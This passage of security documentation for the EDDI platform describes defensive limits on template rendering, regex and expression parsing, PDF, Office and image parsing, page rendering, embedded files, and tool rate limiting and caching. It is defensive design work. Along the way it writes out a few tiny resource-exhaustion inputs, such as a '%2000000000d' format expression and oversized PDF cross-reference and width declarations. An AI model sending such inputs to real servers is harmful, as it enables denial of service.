| `eddi.templating.max-output-chars` | `2000000` | Characters one render may produce, and the length of any single string an expression evaluates to while rendering |
| `eddi.templating.max-iterations` | `100000` | Loop iterations per render, summed over all (nested) loops; an iterable larger than this is rejected before the loop starts |

A render that exceeds a limit fails like any other malformed template: the output path substitutes an empty string and logs it, and every other caller handles it exactly as it handles a template syntax error. `0` disables a limit — only do that for a deployment whose agent configurations are fully trusted.

`str.replace` and `str.concat` apply the output bound *before* they allocate: the size the call would produce is computed first and refused with the same `TemplateLimitExceededException` a too-long rendered value raises. `str:fmt`/`str:format` and the `String.fmt`/`format` instance forms do the same: an upper bound for the formatted length is computed from the format specifiers (literal text, and per specifier the larger of its width and its content — the argument's length for `%s`, a numeric bound plus the precision for numbers) and refused before `String.format` runs, so `{str:fmt('%2000000000d', 1)}` fails in milliseconds instead of allocating 2 GB. A render that still runs out of memory is caught by `processTemplate` and reported the same way, naming the bound, instead of escaping as an `Error`; so is a `StackOverflowError` from a template that nests thousands of sections.

`quarkus.qute.timeout` (default 10 s) bounds the wall-clock time of one render. EDDI's resolvers render synchronously, so the timeout is enforced from inside the render: every value resolution and every loop iteration checks the render's deadline and fails it once passed, which stops a CPU-bound template that stays under every size and iteration cap.

---

## Parser and Matcher Bounds

Four small parsers and matchers run on text an agent designer or a chatting user controls. Each one has a bound that makes its worst case cheap, and each bound fails closed in a way the caller can see:

| Parser | Reached by | Bound | On exceeding it |
|---|---|---|---|
| Expression parser (`ExpressionProvider`) | Any client — a `context` entry of type `expressions` is parsed by every `contextmatcher` rule, and — only for a server-generated entry or an agent with `acceptClientProperties` — by the property-setter (see [Agent Config Authoring](agent-config-authoring.md#context-entries-that-set-properties-acceptclientproperties)); also dictionaries, `inputmatcher` text | `eddi.expressions.max-length` (32,768 characters) and `eddi.expressions.max-depth` (32 nested parentheses), checked in one linear scan before parsing; the parser itself works on index ranges of the one string | A client-sent context entry: `413` `input_too_large` before the turn starts. Inside a turn: the task fails, counted and audited like any other task failure |
| Dictionary `regEx` (`RegEx`) | Every token of every user input, against every pattern of the deployed dictionaries | 200 ms per match, enforced through a deadline-checking `CharSequence` (`RegexDeadline`); the pattern must also compile when the dictionary is **saved** | A match past its budget is a miss (logged at WARN); an invalid pattern is refused with `400` at save time, naming the syntax error |
| Guardrail `patterns` (`regex-filter`, `prompt-injection`) and the classifier's `labelPattern` | Every user message (input guardrails, including attachment text and the history window) and every answer (output guardrails) of a guarded LLM task | 250 ms per text for all of one guardrail's patterns together (one shared `RegexDeadline`); `labelPattern` 250 ms over the last 4 KB of the classifier's answer; every pattern must compile when the task is **deployed** | *Could not decide* (`pattern_timeout`; the classifier's answer is `classifier_unparseable`): the guardrail's `failMode` applies: a `block` guardrail failing closed refuses the text; failing open, what was already found is kept (a match still blocks, completed redactions still apply) and otherwise the text passes with a warning. An invalid pattern fails the deploy, naming its line |
| Path expressions (`PathNavigator`) | `fromObjectPath` and the other property-instruction paths in `httpcalls`/`mcpcalls`/`property` configs | 64 `+`/`-` operands per expression (the longest-prefix search is quadratic in that count) | The expression resolves to nothing |

A task that nevertheless overflows the stack — an `Error`, which the pipeline's failure handling did not catch before — is now treated as a task failure: counted under `error.type=stack_overflow`, announced as `task_failed`, audited, and rolled back under strict write.

### Uploaded PDFs: cross-reference entries

PDFBox stores every cross-reference entry a file declares, with no bound of its own. A file of about 150 bytes, one cross-reference stream with `/W [0 0 0]` and a `/Size` of two billion, makes it store two billion entries and exhausts a 256 MB heap in seconds. Every PDF EDDI reads from untrusted bytes (document ingestion, chat attachments, `readAttachment`, the PDF reader tool) is therefore opened through `BoundedPdfLoader`, which replaces PDFBox's cross-reference resolver with one that counts each entry handed to it and stops the parse past **500,000**. PDFBox passes every entry it reads from a classic table or a cross-reference stream through that resolver, so the cap holds whatever form the table takes; a hybrid file that lists objects in both is counted twice and so reaches the cap sooner. A file over the cap is refused with *"This PDF declares more than 500000 objects…"*, and the user is told to split it. The decode budgets that bound what a PDF's streams expand to are separate and unchanged.

Object streams fall under the same cap, before their header is read. PDFBox reads an object stream's header into a map before any entry reaches the resolver: during a lenient rebuild for every object stream it finds, and in an intact file the first time it reads an object from one. The map holds one entry per pair read, until `/N` pairs have been read or `/First` is reached. Five million short header entries decode to under 50 MB, inside the stream decode budgets, but the map takes hundreds of MB of heap. `/N` is the bound the cap can use, so `BoundedPdfLoader` adds each object stream's `/N` (direct or indirect) to a per-document total when PDFBox opens the stream to read it, once per stream (keyed by where its data starts), and refuses the file with the same message once the total passes 500,000. PDFBox catches every exception in a few places, such as while it works out a font's space width, so a refusal raised there would be logged and ignored. Every later object stream is still refused, and the extractors check after reading whether a refusal happened, so the file is refused rather than returned as partial text.

`BoundedPdfLoader` also refuses a file that chains more than **1,000** cross-reference sections through `/Prev`: a genuine file has one per incremental save, and each section costs heap even when it holds no entry. The structure reader, the slice builder and every window of a large PDF read from disk (`PdfWindowReader`) parse through the same loader and check after reading for a refusal PDFBox swallowed, so no reader of an untrusted PDF calls `Loader.loadPDF` directly.

PDFBox's lenient repair is held to the same cap. The repair scans the whole file for `N 0 obj` markers and keeps what it finds in maps of its own before it hands anything to the resolver, and it runs not only for a broken table: an intact file triggers it as soon as a page names an object the table lacks, after the resolver is gone, so that path was never refused at all. Before a lenient parse, `BoundedPdfLoader` counts in one pass the markers that scan could store an entry for: `obj` after whitespace for its object map and, counted apart, `xref` after whitespace and `/XRef` for its lists of table offsets. A file with more than 500,000 of either is refused. The repair also adds the objects that object streams list to its map. Those have no marker and are held by the separate `/N` total, so that map can reach about twice the cap, not more. Most files have no more markers than table entries and are unaffected, but a file can have more: old object bodies no table lists any longer, an embedded PDF stored uncompressed, or a stray `obj` in uncompressed content. Such a file is refused past 500,000 markers even if its table is small. In a standalone measurement, a 20 MB file of markers behind one dangling reference used to load and hold about 150 MB; it is now refused in under 0.1 s. A file just under the cap still loads: a full rebuild of about 480,000 objects holds about 170 MB, which fits a 256 MB heap with little room and is what the cap itself allows.

### Uploaded PDFs: what the objects take

**This is a best effort, not a guarantee.** EDDI reads PDFs inside the server, with a library (PDFBox) that has many places where a few
bytes become a large object. Every kind of file known to do that is refused or read in part, as listed below. A new kind could still
fill the heap, which ends a server started with `-XX:+ExitOnOutOfMemoryError`. Reading PDFs in a separate process with its own
memory would close this for good; EDDI does not do that yet. See [what an operator can do](#uploaded-pdfs-reducing-the-exposure).

The limits on unpacked size do not bound memory: PDFBox makes about 90 bytes of the two bytes `[]`. A PDF of 64 KB, with 62 MB of them in
one array, ended a server of any ordinary heap size, and a page count at chat upload was enough to read it. `PdfStructure`
charges every object its cost in memory while PDFBox reads it, at the places where PDFBox starts to parse: the file's body and
trailers, its repair of broken files, object streams, page content, forms, patterns and Type 3 glyphs, and character maps. The
limit is 256 MB for one document, or an eighth of the heap where that is less, and at least 96 MB. It does not depend on the
kind of thread, unlike the allocation counter used for Office files, which counts nothing on a virtual thread and now refuses
to be used on one.

PDFBox then builds fonts, colours and drawing states out of those objects, one for each resource that names them, so forty fonts may
build the same list forty times. `PdfResourceUse` therefore charges a page, before each instruction that uses a resource, for
everything that resource reaches: again for each resource, and at the size of what is built rather than of what was read.

| Risk | Bound | On exceeding it |
|---|---|---|
| Millions of small objects in an array, dictionary, object stream, trailer, form or one drawing instruction | The cost of all objects held at once | The file is refused |
| A CID font's widths for a range (`/W [0 2000000000 500]`) | 131,072 glyphs in one range, each charged | The file is refused |
| A character map's ranges, each one entry for every code | Charged by the codes they stand for | The file is refused |
| `/Widths` or `/Differences` of a simple font with millions of entries | 4,096; such a font has 256 codes | The file is refused |
| One list shared by many fonts, a dash pattern in every saved state, a page in a million article threads | Charged for each use, at the size built | The file is refused |
| A Type 1 program with two billion subroutines, a TrueType font with thousands of character maps or maps that name the same codes again and again, a compact font with thousands of private dictionaries or places outside the program, glyphs whose subroutines call each other twice | What a font can have (`PdfFontGuard`, `PdfGlyphPrograms`) | That program is not used; the text is read with a standard font |
| One long string that many fields, titles, file names or glyphs share, each getting a copy | 4,096 bytes of it are read for a field (`PdfStrings`); a replacement text counts against the text limit for each use; a page slice copies strings of up to 4 MB | The field is cut; the text ends there; the pages are sent as text instead of a slice |
| Codes that stand for hundreds of characters, and ligatures written out as up to 18 letters | The text limit counts characters as they are written, not glyphs | The text ends there |
| Graphics states saved without end (`q q q …`) | 64 deep | The rest is ignored |
| Sizes a drawn page states for a colour: a sampled function's table, its inputs, the inks of a colour, the components of a profile, a function that is a program of megabytes | 1,000,000 samples, 8 inputs, 32 inks, 1, 3 or 4 components, 64 KB. The limits on samples and inputs are the ones a real file is most likely to meet: packaging and prepress PDFs with six or more inks, or very fine tables for four | The page is not rendered; its text is still read |
| Shadings of triangles or patches (types 4 to 7) | Never drawn | Nothing is drawn in their place |
| A clip whose lines all cross, or a clip of text | 300 parts; text does not clip | The box around the clip is used |
| Annotations without a picture of their own | PDFBox would draw one from the file's numbers | They are not rendered |
| One instruction that takes minutes to read | The deadline is asked every 4,096 bytes or objects, not only between instructions | The file is refused |
| A log line for each of a million mistakes | 50 lines from PDFBox per document, then one with the number left out | The lines are dropped, on the console and in the stored log |
| Names and instructions PDFBox remembers for the life of the process | Both tables are emptied past 50,000 | - |
| Many PDFs at once | Every PDF is parsed on a bounded pool: `ExtractionPool` for knowledge bases and background jobs, a second one for chat turns, tools and chat uploads, and the page renderer's two threads. One user never has all chat threads while there are several | A chat turn waits up to 30 s, then is told to try again; an upload is stored without a page count |

### Uploaded PDFs: reducing the exposure

There is no single switch that stops EDDI from reading PDFs itself. What does reduce it:

- **The page count at chat upload is the one path no setting closes.** It is read for every uploaded PDF, whatever the agent does with
  it. It looks at the page list only.
- **Knowledge bases** read every PDF they are given. Let only people you trust edit them, and leave `pdf` out of `mimeTypes` for
  Google Drive and SharePoint folders that outsiders can write to.
- **Agents:** a model that takes PDFs natively gets the file itself, and EDDI does not extract its text. Leave `documents.structure`
  off, and leave the `pdfreader` and `readAttachment` tools out, for agents that do not need them.
- **Page rendering** is off unless an agent sets `documents.images.pageRender` or `documents.tables.image`. It runs the most
  PDFBox code, so turn it on only where pages must be seen.
- **More than one replica**, with automatic restarts, keeps a crash from becoming an outage.
- **Two people together can hold both chat PDF threads** for up to a minute a file, and on a 1 GB heap one person can, as there is
  only one. Others then wait up to 30 seconds and are told to try again.

---

## Office File, HTML and Image Bounds

A knowledge base parses files its editors upload, files anyone may have put into an indexed Google Drive or SharePoint folder, and the pages of crawled sites. A small file can ask a parser for far more than it is long: a 250 KB Word file kept one busy for hours, a 2 KB one made it hold 5 GB, and a 400-byte TIFF made the JDK allocate 2 GiB. An allocation that fails ends a server started with `-XX:+ExitOnOutOfMemoryError`, as the container image is, so every limit refuses the file before the allocation. The web page reader tool parses pages under the same limit. Chat attachments and personal library files do not reach these parsers; images inside a PDF read in chat reach the JPEG decoder, which has the same limit on passes there.

| Risk | Bound | On exceeding it |
|---|---|---|
| Time spent in an Office file or page | 60 s in a run, 10 s at upload (`ExtractionBudget`), asked while an archive is unpacked, between XML events, and each time a parser reads on within one | The file is refused |
| What a file makes the reader keep | Every string and entry kept from an Office file is charged as it is read, at most 96 MB together; names, namespace addresses, part paths and relationship targets have at most about 1,000 characters; one element 8 MB | The whole file is refused, never read in part: without its styles, a Word file would show the text they hide. With `visibleTextOnly`, a Word file whose styles are damaged, or not where it says, is refused for the same reason |
| Memory taken in a way nobody listed | All the reading thread allocates, as the JVM counts it: 192 MB and 200 bytes for each unpacked byte of an Office file, 128 MB for the tree of an HTML page or sitemap (`BoundedHtml`) | The file is refused; a crawled page is skipped |
| Prefixes looked up against every namespace declaration in scope | 256 words in one `mc:Ignorable`, `mc:ProcessContent` or `Requires`, each distinct prefix looked up once; 1,000 declarations in scope | Refused as damaged |
| Slow files taking the threads chat runs on | Parsing and image decoding run on `ExtractionPool`: one to four platform threads per node, by processors and heap. A parser that ignores its limit is interrupted 5 s later and its caller released | Other ingestion waits; chat does not |
| Memory of concurrent uploads | Four uploaded files handled at once per node, 32 waiting without their bytes loaded; of these one user has at most two and eight | `429` with `Retry-After`, or the file is listed as refused |
| A TIFF's claimed sizes | The JDK's reader never sees the file's own directory. `ImageHeaderGuard` writes it a new one of the 22 fields EDDI reads, each checked against the file and the others: exactly the strips or tiles the image's size calls for, each with a place and a length inside the file; at most 16 samples a pixel, and 1 to 16, 32 or 64 bits a sample. Any other field is left out, so a size stated under one has no effect | The image is refused, at upload and in a run |
| Images inside images | A JPEG-compressed TIFF and a BMP wrapping a JPEG or PNG carry a second header with sizes of its own | Refused |
| Very wide images | The full-width rows a reader unpacks count against the 128 MB a decode may take: a PNG of 100,000,000 × 1 pixels is within the pixel cap and needs over 2 GB | Refused |
| A JPEG of thousands of passes | At most 100 scans; each goes over the whole image inside native code that cannot be interrupted. Other decodes stop at 60 s | Refused |
| A file that ends the server all the same | The document a lost run was processing is charged an attempt ([The work table](rag.md#the-work-table)). An upload being checked and a crawled page have no such count | Given up after `eddi.rag.ingestion.work.max-attempts` |

What decides the largest allocation of the other image formats: a PNG's chunks are checked against the file before they are read, and its rows are counted as above; a GIF has at most 65,535 pixels a row and fixed tables; a BMP's palette, profile and run-length data are read in pieces, so they take what the file has; a JPEG's coefficients are computed from its frame header and count against the 128 MB.

What one file may hold in all is listed for each format in [rag.md](rag.md#limits-and-why-each-one-is-there).

---

## PDF Image Bounds

A PDF's images are the part of the file whose declared size has least to do with its real size: a hundred bytes of dictionary can declare a 100,000 × 100,000 raster, a few hundred kilobytes of Flate data can decompress to gigabytes, and a page can draw a form that draws itself. Every PDF read already runs under two bounds: a raw-byte pre-scan of its compressed streams, and a decode budget that counts what PDFBox's filters decode (64 MB per stream, 128 MB per document by default). Neither covers image rasters. The pre-scan skips image streams, and the budget counts what a filter writes, not the raster or buffer PDFBox then sizes from the image's dictionary.

The image reader (`PdfImageCollector`, `ImageDecodeGuard`, `Jbig2Guard` and `ImageNormalizer` in `modules/ingestion/extract`) closes that gap. It runs when a part of a PDF is read as blocks with `documents.images.mode` set ([langchain.md → Images in a document's parts](langchain.md#images-in-a-documents-parts)); **nothing reads a part as blocks yet in this version**. Small images, rules and logos are left out by their declared size and the hash of their raw bytes, so nothing is decoded to decide; at most `images.maxPerUnit` images of a part and `eddi.documents.images.max-per-document` (300) of a document are decoded and stored.

Every size is checked as PDFBox reads it, because a check on one number and an allocation from another is no check:
- An inline image's abbreviated keys are read first (`/W` before `/Width`, `/F` before `/Filter`). An XObject's size, stencil flag and filters are read from the full keys only, but its colour space and bit depth from the full key and then the abbreviation (`/ColorSpace` then `/CS`), as `PDImageXObject` reads them. Decode parameters are found as PDFBox's filters find them, for both: `/DP` before `/DecodeParms`, a dictionary for one filter name, an array for an array of filters, and none otherwise.
- Only `DeviceGray`, `DeviceRGB` and `DeviceCMYK` are built-in names (for an inline image also `/G`, `/RGB` and `/CMYK`). Every other name, `/Lab` and `/Indexed` included, is followed through the resources the way PDFBox follows it, through `/DefaultGray`, `/DefaultRGB` or `/DefaultCMYK` where those replace a device space; a dictionary with a `/ColorSpace` entry is that entry. Under the top level every colour space PDFBox builds is followed too: a Separation's or DeviceN's alternate, a DeviceN's process and spot spaces, an ICC profile's alternate and an Indexed space's base. A name that resolves to nothing, a tree deeper than 8 levels (a colour space that names itself, say) or of more than 256 colour spaces is refused.
- A JPEG is checked against its own frame header as well as its dictionary.

| Risk | Bound | On exceeding it |
|---|---|---|
| Huge declared image | Before PDFBox builds a raster or a decode buffer, `eddi.documents.images.max-pixels` (40 MP) caps each of these: the image's width × height, every mask it carries (`/SMask`, a stream `/Mask`), the image PDFBox builds when it applies a mask (at the larger width and the larger height of the two), and a CCITT image's buffer (sized from its decode parameters' `/Columns`). The decoded samples plus those buffers and rasters must also fit what the document's decode budget has left. The arithmetic is exact `long` arithmetic | That image is refused; the rest of the document is read |
| Colour spaces | The component count is read from the colour space, a stencil's included when it names one. More than 32 anywhere in its tree (a DeviceN with more colourants, an ICC profile claiming more, a Separation over such a DeviceN) is refused, not costed as 32. The widest space the pixels are converted through is costed as a raster of its own at the image's size. Four is assumed where the colour space does not say. An image converted through a DeviceN space — which PDFBox does through a cache of one entry per distinct pixel value — may hold at most 262,144 distinct values: the smaller of its sampled pixels and what its sample bits can tell apart | That image is refused |
| A JPEG's frame header disagreeing with its dictionary | The JPEG decoder sizes its raster from the frame header. The header must be found within the first 4 MiB, after one line feed at most, with only known segments before it (a stuffed `FF 00` or an unknown marker refuses the image), and must match the declared width and height and pass the same checks. The header is read without running the JPEG decoder, also behind another filter. A JPEG soft or stencil mask must have DCT as its only filter and is checked the same way, at full size, and JBIG2 or JPEG 2000 in a mask refuses the image. An inline JPEG is checked at full size, because PDFBox decodes it without subsampling | That image is refused |
| CCITT decode buffers | Every CCITT stage of every stream — an image, its masks, a second CCITT filter in a chain — is checked as PDFBox decodes it: its buffer, sized from `/Columns` and the rows, must fit what the decode budget has left before the filter allocates it | The document is refused, as for any PDF over its budget |
| Flate bomb inside an image | The decode budget counts the image's decoded bytes like any other stream's | The document is refused, as for any PDF over its budget |
| Page and form content | A page's content is charged to the decode budget before it is parsed, including the unfiltered and single-Flate streams PDFBox reads past its counted filters. An unfiltered form is charged again on every draw | A read of several pages as text and figures is made once more without the pages whose programs are too large together, under a fresh budget of the same size and in what is left of the same time; those pages are named. Otherwise, or when that exceeds the budget too, the document is refused, as for any PDF over its budget |
| Form XObjects drawing each other | Followed 8 deep at most. A form that is already being drawn is not drawn again. Every operator counts against one cap per read (5,000,000), forms included however often they are drawn. The deadline is checked every 1,024 operators and on every form drawn. A form PDFBox cannot read is skipped | Past the depth or on a cycle the form is skipped. Past the cap the read stops and says it was cut. Past the deadline the document is refused |
| Many images | At most 10,000 draws are recorded per read. An inline image keeps at most 1 MiB of its bytes, and a read keeps 16 MiB of inline images in all | Past the draw cap the read stops and says it was cut. Over the inline caps the draw is listed without its pixels |
| Deep `q` nesting | `q` nests at most 64 deep within one page or form. Each form keeps its own count | A deeper `q` and the `Q` that closes it are ignored. That keeps the read bounded; positions inside such a file may be off |
| Codecs without a decoder | JPEG 2000 is refused before PDFBox is asked anything | That image is refused |
| A JBIG2 stream's own headers | The JBIG2 decoder (`org.apache.pdfbox:jbig2-imageio`) sizes its page and region bitmaps from the stream's segment headers, not the dictionary. `Jbig2Guard` walks those headers first — the `/JBIG2Globals` stream, then the image's, as PDFBox concatenates them — without decoding. Admitted only: an XObject whose only filter is `JBIG2Decode`; no file header; at most 256 segments, each with a known length inside the stream and at most 64 referred-to segments; only page information, generic and generic-refinement regions, end of stripe/page/file, profiles and extensions; one page whose width and height are the dictionary's (or, striped, whose stripes end above the dictionary's height); every region inside it; the page and its regions together within what the decode budget has left and at most four pages' worth of pixels. Symbol dictionaries, text regions, patterns, halftones and custom tables size their bitmaps inside coded data and are refused. No JBIG2 reader registered (the plugin missing from the class path) is refused too | That image is refused, before the decoder runs |
| Re-encoding | Images are decoded subsampled to near 1,568 px on the longer edge, scaled to fit it and encoded to at most 10 MiB. A JPEG is passed through byte for byte, without being decoded, only when it would look the same anywhere. That means: an 8-bit baseline or progressive JPEG of one or three components, in plain gray or RGB, with no masks, no `/Decode` array, no decode parameters, not a stencil, and with a frame header that agrees with its dictionary | That image is refused |

Images are collected without decoding them. A collection keeps one small record and a stream handle per draw, plus at most 16 MiB of inline image bytes, never decoded pixels. A test reads 10,000 images of 128 × 128 in a JVM limited to 256 MB to prove it; holding their pixels would need about 650 MB. Text, fonts and Type 3 glyphs are never interpreted while images are collected.

**Residual:**
- A page or form made of millions of operands and no operator is held by PDFBox's parser as one list. Its size is bounded only by the decode budget charged for that content, as on the text path.
- A progressive JPEG is decoded by the JDK's native decoder, which allocates its coefficient buffer at the full frame size, outside the Java heap and the budget. The pixel cap bounds that size to 40 MP.

---

## PDF Page Rendering

With `documents.images.pageRender` or `documents.tables.image` set, EDDI renders pages, vector figures and ruled tables of a PDF as images ([document-handover.md](document-handover.md#rendered-pages-figures-and-tables)). Rendering is the one place EDDI **executes a page's drawing program**: every path, glyph, shading, form and annotation appearance the author wrote. A page of a few hundred compressed bytes can loop a form a billion times. So rendering (`PdfPageRenderer`, `DeadlinePageDrawer`, `RenderExecutor` and `RuledRegionFinder` in `modules/ingestion/extract`) is treated as untrusted work:

| Risk | Bound | On exceeding it |
|---|---|---|
| A page that never finishes | Renders run on two dedicated daemon threads behind a queue of four, never on a conversation's thread. A read's renders get `eddi.documents.render.deadline-seconds` (30) from the moment a render thread takes them; one that waits a whole deadline for a thread is withdrawn as busy, never counted as a timeout. The drawer checks the deadline, an abandon flag and the thread's interrupt every 256 operators and glyphs and at every form | The page in progress stops at the drawer's next check and becomes a placeholder, the pages already rendered are kept, and a page that had nearly the whole deadline to itself is not drawn again (a manifest warning, per split configuration). Once four such pages are named and nothing of the document was ever drawn, only a page asked for by itself is still tried; past 20 such pages, or when opening the document takes the whole deadline, it is not rendered any more. A render that has not returned two seconds after its deadline — stuck inside one operator — is **abandoned**: the caller returns, sets the flag and interrupts the thread. A deadline reached between pages only leaves the rest as placeholders. A turn that can give the drawing less than the deadline gives no page up for good; such a page is left alone for half an hour, per instance, after two tries, one of them with a read to itself, or after three deadlines spent on it. After four different pages in a row without any drawing kept, only a page asked for by itself is still tried, for up to half an hour |
| A render stuck inside one operator | The abandoned thread is held until the operator ends. With both threads held, the queue fills | A further read is refused at once with placeholders ("busy"); it never waits behind a stuck render |
| Operators | 20,000,000 operators and glyphs per read, forms included however often they are drawn | That rendering is a placeholder |
| Form nesting, `q` nesting | Forms 8 deep, never inside themselves; transparency groups and soft masks 4 deep; `q` 64 deep | Deeper forms, groups and masks are skipped; deeper `q`/`Q` pairs are ignored |
| Images the page draws | Each image passes the same checks as an extracted image ([PDF Image Bounds](#pdf-image-bounds)) before PDFBox decodes it, at full size because the renderer does not subsample: declared pixels, masks, colour spaces, JPEG frame and JBIG2 segment headers, the decode budget. JPEG 2000 is not drawn | The image is left out of the rendering; the rest of the page is drawn |
| The rendering's own raster | Its size is fixed before anything is allocated: `images.renderDpi`, at most `eddi.documents.render.max-dpi` (200), lowered until the longest edge is at most `images.maxEdgePx` and never above 2,048, and the pixels at most `eddi.documents.images.max-pixels`. One page raster is held at a time, plus at most four transparency-group or soft-mask rasters nested inside it (each at most the page raster's size: about 84 MB in all at 2,048 px), and a read's encoded renderings together at most 32 MB | Past 32 MB, the rest of the read's renderings are placeholders |
| Decoded streams | The render opens its own copy of the document on the render thread, through the bounded loader, with a decode budget armed **on that thread** (the budget is per thread; the reader's would not see it). The reader's document is never touched by two threads | The rendering fails and becomes a placeholder |
| Volume | At most `eddi.documents.render.max-pages-per-window` (30) renderings per read and `eddi.documents.render.max-pages-per-document` (300) stored per document; a rendering stored once is found again, not rendered again. A model without vision gets none | Placeholders |
| Finding the regions | `RuledRegionFinder` walks the page's drawing operators without drawing: 5,000,000 operators per read, the read's deadline every 1,024, forms 8 deep, 4,000 path pieces per page, 4 regions of each kind per page. Type 3 glyphs are not followed | Past the piece cap a page gets no regions; past the operator cap later pages are not looked at |

**Fonts.** The container image adds `fontconfig` and `liberation-mono-fonts` (with their dependencies `freetype`, `harfbuzz`, `graphite2`, `libpng`, `libbrotli`, `xml-common`), from the UBI 10 repositories. Without a working font system, a startup probe renders a test page, logs one WARN and rendering counts as `NEVER`.

**Residual:**
- A render stuck in native code (the JDK's image or colour libraries) holds its thread until it returns; the deadline frees the caller, not the thread. At most two threads can be held, after which rendering refuses work rather than queueing it.
- The disable flag is kept in the manifest of one split configuration: an agent with another `split` block can cost one more timeout before its manifest records it too.
- The JBIG2 plugin is an Image I/O plugin: the service loader registers its reader for the whole JVM. Within EDDI only PDFBox's `JBIG2Decode` filter asks for that format; any other library in the process that reads images through Image I/O would now find a JBIG2 reader too. The plugin keeps decoded page bitmaps in a process-wide cache of soft references, which the garbage collector empties under memory pressure.

### Table detection

Tables are found from the positions the text read produces and the strokes `RuledRegionFinder` already records, without drawing and without a second parser (`TableDetector`, `PageTables` in `modules/ingestion/extract`). The inputs are document data and are bounded like everything else read from a PDF: at most 30,000 glyphs kept per page (a page with more gets no tables), 1,000 rows, 64 columns and 20,000 cells per table (a grid with more is no table), 2,000 characters per cell, 100 tables per read; table text counts toward the read's character cap, and detection runs inside the text read's deadline. A fault in detection costs the page its tables, not the read. A table below `eddi.documents.tables.min-confidence` stays text, so a doubtful grid never reorders a document's content. Cell text is data: it is fenced as retrieved data in a message and comes behind the data header in `exportTable`'s result; CSV files written by `exportTable` defuse cells that a spreadsheet would run as formulas. A table file is a derived `TABLE` view of the PDF, counted against the PDF's per-source caps and its owner's quota, and readable only by whoever can read the PDF.

## PDF Embedded Files

A PDF can carry other files inside it: in its `EmbeddedFiles` name tree, or attached to a page by a file-attachment annotation. Such a file can be anything — an executable, an archive, another PDF with attachments of its own — and its name and declared type are whatever the author wrote. EDDI looks at embedded files only for an LLM task with `documents.audio.extract: true` ([document-handover.md → Embedded audio files](document-handover.md#embedded-audio-files)); otherwise none is enumerated.

| Threat | Control | Outcome |
|---|---|---|
| Executable, archive or script disguised as audio (`setup.exe` renamed `song.mp3`, a declared subtype of `audio/mpeg`) | A file's type comes only from its own first bytes (`MimeValidator` signatures); the name and the declared subtype are ignored. Only `audio/*` by signature is read further or stored | Listed in the manifest with an unknown type; the collector reads only its first 64 KB, never stores it (the PDF pre-scan may still decode a Flate stream, within the decode budget, before the type is known), never offered for download |
| Nested PDFs, archives | Never opened, expanded or recursed into | Listed only |
| Flate bomb in an embedded file | First, the raw-byte pre-scan that every PDF read runs refuses a compressed stream that expands past the per-stream bound (64 MB), embedded files included. Below that, embedded streams are read by EDDI's own bounded reader, not PDFBox's (which decodes a whole stream into memory first): every byte produced is charged to the document's decode budget, and a read never asks for more than the per-stream bound, what the decode budget has left, or what the part's decode allowance has left. Audio is read after the part's text, so it only takes what the text left. Any encoding other than none or a single `FlateDecode` without a predictor is not read | Past 64 MB the document is refused, as for any PDF over its bounds; below it, a file that does not fit becomes a placeholder and the rest of the document is read |
| Enumeration cost | At most `eddi.documents.embedded-files.max-enumerated` (50) files per read; name-tree nodes walked iteratively, each node once, at most 10,000 entries examined; at most 2,000 annotations per page; the read's deadline checked throughout | Past a cap the rest are not looked at, and the part says so |
| Hostile names | A name is cleaned of control and format characters, stripped of any folder part, cut to 200 characters and never used as a path or as the stored file's name (`audio-<id>.<ext>`). Where it reaches a model it is fenced as document data, its brackets and quote marks replaced | Data, never instructions or a path |
| Long or large audio | A file is taken only when its headers give a duration within `audio.maxDurationSeconds` (600); at most `audio.maxFiles` (10) per document; stored as derived `AUDIO` files under the PDF's derived-file caps and its owner's quota | A placeholder and an `attachments:errors` entry |

**Residual:** a duration is read from the file's own headers, so a file may claim to be shorter than it is; what bounds it is its size (above). Sound annotations and Screen/RichMedia annotations are not read.

---

## Tool Execution Pipeline

All tool invocations — both built-in and HTTP-call-based — are routed through `ToolExecutionService.executeToolWrapped()`. This ensures consistent security and operational controls:

```
Tool Call ──▶ Rate Limiter ──▶ Cache Check ──▶ Execute Tool ──▶ Cost Tracker ──▶ Result
```

### Rate Limiting

- **Algorithm:** Token-bucket per **dispatch name** — the `@Tool` method the model called
- **Configuration:** `enableRateLimiting` (default `true`), `defaultRateLimit` (default `100`), `toolRateLimits` (per-tool overrides)
- **Key resolution:** a `toolRateLimits` entry may be keyed on the dispatch name (`searchWeb`) or on the built-in slug (`websearch`, the same token as `builtInToolsWhitelist`). The dispatch name is checked first, then the slug, then `defaultRateLimit`
- **Bucket granularity:** a slug-keyed limit sets the value for every operation of that tool but each operation keeps its **own** bucket. `{"websearch": 30}` grants `searchWeb`, `searchNews` and `searchWikipedia` 30 calls/minute *each*. To bound a single operation, key it by dispatch name
- **Behaviour:** Requests exceeding the limit receive a "Rate limit exceeded" error message returned to the LLM, which can then retry or use a different approach

### Smart Caching

- **Key:** `scopeTag|toolName:arguments`. Arguments longer than 2048 characters are replaced by their SHA-256 hex digest to keep keys bounded; shorter arguments are inlined verbatim
- **Scope tag — this is a data-isolation boundary:**
  - `u:<first 32 hex chars of SHA-256(userId)>` for `user` scope (the default). The raw user id never appears in a key
  - `c:<conversationId>` for `conversation` scope
  - `g` for `global` scope
  - When `user` scope is in effect but no user id is available, the entry falls back to the narrower `c:` partition. If neither a user id nor a conversation id is available, **no tag can be derived and the cache is bypassed entirely** — nothing is read and nothing is stored. A placeholder is deliberately never substituted, because that would put every unattributable request back into one shared partition
- **Configuration:** `enableToolCaching` (default `true`), `toolCacheScopes` (per-tool overrides, keyed on the dispatch name or the built-in slug — dispatch name wins, same vocabulary as `toolRateLimits` and `toolPricing`), `defaultToolCacheScope` (task-level default, effectively `user`)
- **Per-conversation tools are never cached:** a tool built per turn with that conversation's state (it is not a shared CDI bean — the attachment, dynamic-agent, artifact and user-memory tools) is neither read from nor written to the cache, whatever the scope, because its result depends on state that changes within a conversation
- **Side-effecting sources are opt-in:** HTTP-call, MCP and A2A tools are cached only when named in `toolCacheScopes` — a cache hit skips the call, and for a write that means the write never happens. Keys also carry the tool's source and the agent id, so same-named tools of different agents never share an entry
- **Personal credentials are never cached:** an HTTP call whose request carries a `${caller:…}` value, a `${context:…}` secret, a connection that is not `SERVICE` or a secret vaulted for the conversation's user runs every time, even when `toolCacheScopes` names it; `${vars:…}` and vault secrets are judged by what they hold
- **Calls that read the conversation are never cached:** the same holds for an HTTP call with a `{properties.…}`, `{context.…}`, … anywhere in its request, because the key holds the call's parameters and not what the conversation held ([the rule](langchain.md#tool-cache-scoping))
- **Shared discussions have their own partition:** while people other than its starter read a group discussion, the `u:` and `c:` tags end in `|discussion:<id>`, so entries from the starter's private chats or from before somebody joined are not read there
